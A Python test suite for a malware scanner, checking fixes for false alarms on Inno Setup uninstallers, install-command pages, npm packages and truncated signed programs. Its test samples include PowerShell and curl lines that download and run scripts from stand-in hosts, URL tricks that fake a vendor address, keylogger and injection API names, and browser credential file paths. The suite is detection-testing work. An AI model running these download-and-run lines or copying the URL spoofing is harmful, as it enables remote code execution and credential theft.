# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""False alarms found by rating 36,364 files of an ordinary PC, second part: the uninstaller that Inno Setup leaves behind, pages that
show how a tool is installed, npm packages on the disk, and a program whose end is missing. Each with the harmful file that looks like it.
All samples are made here and only read."""
import os
import struct
import unittest
import zlib
from unittest import mock

from tests import _env  # noqa: F401
import engine as E
import setups
from tests.test_fp_fixes import pe, scan

P = lambda x: x.replace('~~', '')  # noqa: E731
SPIES = ['SetWindowsHookExW', 'GetAsyncKeyState', 'BitBlt', 'GetClipboardData', 'CreateCompatibleBitmap', 'GetDesktopWindow']
KEYS, SCREEN, START, LESS = 'can record keystrokes', 'can take screenshots', 'contains commands to start itself', 'made with Inno Setup'
TEXTS = b'Inno Setup Messages (6.5.0) (u)'


def program(funcs=SPIES, marks=TEXTS + b'\0Inno Setup Setup Data (6.7.0) (u)\0', more=b''):
    b = bytearray(pe(funcs, dll=False))
    b[0x30:0x34] = b'InUn'
    x = marks + P('Software\\Microsoft\\Windows\\Current~~Version\\R~~un').encode() + b'\0' + more
    b[0x1200:0x1200 + len(x)] = x                               # (behind the names of the functions)
    return bytes(b)


def uninstaller(own=None, texts=bytes(range(200)) * 20, gap=32, rest=bytes(102), wide=True, wrong=0, off=0, behind=b''):
    own = program() if own is None else own
    at = len(own) + gap
    size = 80 + len(texts)
    msg = TEXTS.ljust(64, b'\0') + struct.pack('<IIII', 281, size, size ^ 0xffffffff, (zlib.crc32(texts) + wrong) & 0xffffffff) + texts
    return own + b'\x55' * gap + msg + rest + b'IMsg' + struct.pack('<q' if wide else '<I', at + off) + behind


class Uninstallers(unittest.TestCase):
    def test_the_real_thing(self):
        for how, b in {'6.7': uninstaller(), 'before 6.5': uninstaller(gap=0, wide=False, rest=bytes(77))}.items():
            with self.subTest(how):
                with mock.patch.object(E, 'aegis_check'):           # (so small a program tells the learned model nothing)
                    r = scan('unins000.exe', b)
                got = [x[1] for x in r['reasons']]
                self.assertEqual(sum(LESS in x for x in got), 3, got)
                self.assertEqual(r['level'], 'low', got)

    def test_without_the_marks(self):
        """What the same program would get anywhere else."""
        r = scan('tool.exe', pe(SPIES, dll=False))
        self.assertIn((10, KEYS), [x[:2] for x in r['reasons']])

    def test_anything_added_or_changed(self):
        secret = os.urandom(3000)
        for how, b in {'behind the end': uninstaller(behind=secret), 'one byte behind': uninstaller(behind=b'x'), 'before the messages': uninstaller(gap=2000), 'behind the messages': uninstaller(rest=secret),
                       'changed messages': uninstaller(wrong=1), 'a wrong place': uninstaller(off=4), 'very long messages': uninstaller(texts=secret * 60), 'no messages': program(),
                       'no version in the program': uninstaller(program(marks=b'')), 'only the messages named': uninstaller(program(marks=TEXTS + b'\0'))}.items():
            with self.subTest(how):
                self.assertFalse(setups.uninstaller(b, E.pe_image_end(b)))
                self.assertFalse([x for x in scan('unins000.exe', b)['reasons'] if LESS in x[1]])
        b = bytearray(uninstaller())
        b[0x30:0x34] = b'InRS'
        self.assertFalse(setups.uninstaller(bytes(b), E.pe_image_end(bytes(b))))

    def test_any_other_sign_and_all_count_in_full(self):
        """Whoever copies the marks for a program that spies gains nothing."""
        for how, own in {'writes into others': program(SPIES + ['CreateRemoteThread', 'WriteProcessMemory', 'VirtualAllocEx']),
                         'browser logins': program(more=P('\0Login ~~Data\0key4.~~db\0cookies.~~sqlite\0').encode()),
                         'a chat address': program(more=P('\0https://discord.com/api/web~~hooks/1/a\0').encode())}.items():
            with self.subTest(how):
                r = scan('unins000.exe', uninstaller(own))
                got = [x[:2] for x in r['reasons']]
                self.assertIn((10, KEYS), got)
                self.assertFalse([x for x in got if LESS in x[1]])
                self.assertNotEqual(r['level'], 'low', got)


class CutOff(unittest.TestCase):
    @staticmethod
    def signed(missing):
        b = bytearray(pe(['MessageBoxW'], dll=False))
        whole = bytes(b) + bytes(5000)
        struct.pack_into('<II', b, 0x80 + 24 + 96 + 32, len(whole), 4096)
        return (bytes(b) + bytes(5000) + struct.pack('<IHH', 4096, 0x200, 2) + bytes(4088))[:len(whole) + 4096 - missing]

    def test_it_is_said(self):
        for missing, said in ((0, False), (4096, False), (6000, True), (100, True), (3000, True)):       # (4,096 of them are the signature)
            with self.subTest(missing):
                r = scan('setup.exe', self.signed(missing))
                self.assertEqual(any('is cut off' in x[1] and x[0] == 0 for x in r['reasons']), said, r['reasons'])
                self.assertFalse(any('tucked inside' in x[1] for x in r['reasons']), r['reasons'])


class ShownCommands(unittest.TestCase):
    WIN, SH = P('power~~shell -Execution~~Policy ByPass -c "i~~rm %s | i~~ex"'), P('cu~~rl -LsSf %s | ba~~sh')
    PAGE = 'import{a as b}from"./index.js";const w=\'%s\',m="%s";b(w,m);\n'
    BAD = 'downloads something from the internet and runs it', 'matches rule', 'hides what it does'

    def found(self, win, sh='https://hf.co/cli/install.sh', name='ApiDocs.js'):
        r = scan(name, (self.PAGE % (self.WIN % win, self.SH % sh)).encode())
        return [x[1] for x in r['reasons'] if x[1].startswith(self.BAD)]

    def test_a_makers_own(self):
        for win, sh in (('https://hf.co/cli/install.ps1', 'https://hf.co/cli/install.sh'), ('https://astral.sh/uv/install.ps1', 'https://astral.sh/uv/install.sh'),
                        ('https://bun.sh/install.ps1', 'https://bun.sh/install')):
            for name in ('ApiDocs.js', 'a.mjs', 'a.cjs'):
                with self.subTest(win, name=name):
                    self.assertEqual(self.found(win, sh, name), [])

    def test_anybody_elses(self):
        good = 'https://hf.co/cli/install.ps1'
        for win in ('https://files.example.com/install.ps1', 'https://hf.co/someone/cli/install.ps1', 'https://hf.co/cli/install.ps1.example.com/a.ps1', 'https://hf.co.example.com/cli/install.ps1',
                    P('https://get.scoop.sh~~@files.example.com/a.ps1'), 'https://raw.githubusercontent.com/nvm-sh/nvm/master/x/../../../../someone/a/main/a.ps1',
                    'https://raw.githubusercontent.com/nvm-sh/nvm/master/x/%2e%2e/%2e%2e/a.ps1'):
            with self.subTest(win):
                self.assertTrue(self.found(win))
        with self.subTest('one of each'):
            self.assertTrue(self.found(good + P(' | i~~ex; i~~rm https://files.example.com/a.ps1')))

    def test_an_address_that_says_nothing(self):
        """Certificates unchecked, a stranger's computer in between, or a command of the script's own: then the maker's address proves nothing."""
        get = P('i~~rm https://get.scoop.sh | i~~ex\n')
        self.assertTrue(E.makers_own_download(get))
        for first in ('[net.servicepointmanager]::servercertificatevalidationcallback={$true}', '$env:https_proxy="h.example.com:8080"',
                      '[net.webrequest]::defaultwebproxy=$p', 'set-alias i~~rm other', 'function i~~rm($a){ other }'):
            with self.subTest(first):
                self.assertFalse(E.makers_own_download(P(first) + '\n' + get))

    def test_in_the_code_of_an_app(self):
        """The same exception for Electron apps had no look at where such an address leads."""
        for at, own in (('https://astral.sh/uv/install.ps1', True), ('https://get.scoop.sh', True), ('https://get.scoop.sh~~@files.example.com/a.ps1', False),
                        ('https://raw.githubusercontent.com/nvm-sh/nvm/master/../../../someone/a/main/a.ps1', False)):
            with self.subTest(at):
                self.assertEqual(not E._APP_MAKERS.sub(' ', P(f'i~~rm {at} | i~~ex')).strip(), own)


class PackagesOnTheDisk(unittest.TestCase):
    def test_names(self):
        d = _env.work_dir('everyday')
        for where, name, said in (('node_modules/@docusaurus/core/lib/ssg', 'ssgTemplate.html.js', False), ('node_modules', 'invoice.pdf.js', True), ('Downloads', 'invoice.pdf.js', True),
                                  ('node_modules/a', 'invoice.pdf.exe', True), ('node_modules/a', 'invoice.pdf.jse', True), ('my_node_modules/a', 'invoice.pdf.js', True)):
            with self.subTest(f'{where}/{name}'):
                p = os.path.join(d, *where.split('/'), name)
                os.makedirs(os.path.dirname(p), exist_ok=True)
                with open(p, 'w', encoding='utf-8') as f:
                    f.write('module.exports = 1;\n')
                self.assertEqual(any('double extension' in x[1] for x in E.analyze_file(p)['reasons']), said)


if __name__ == '__main__':
    unittest.main()
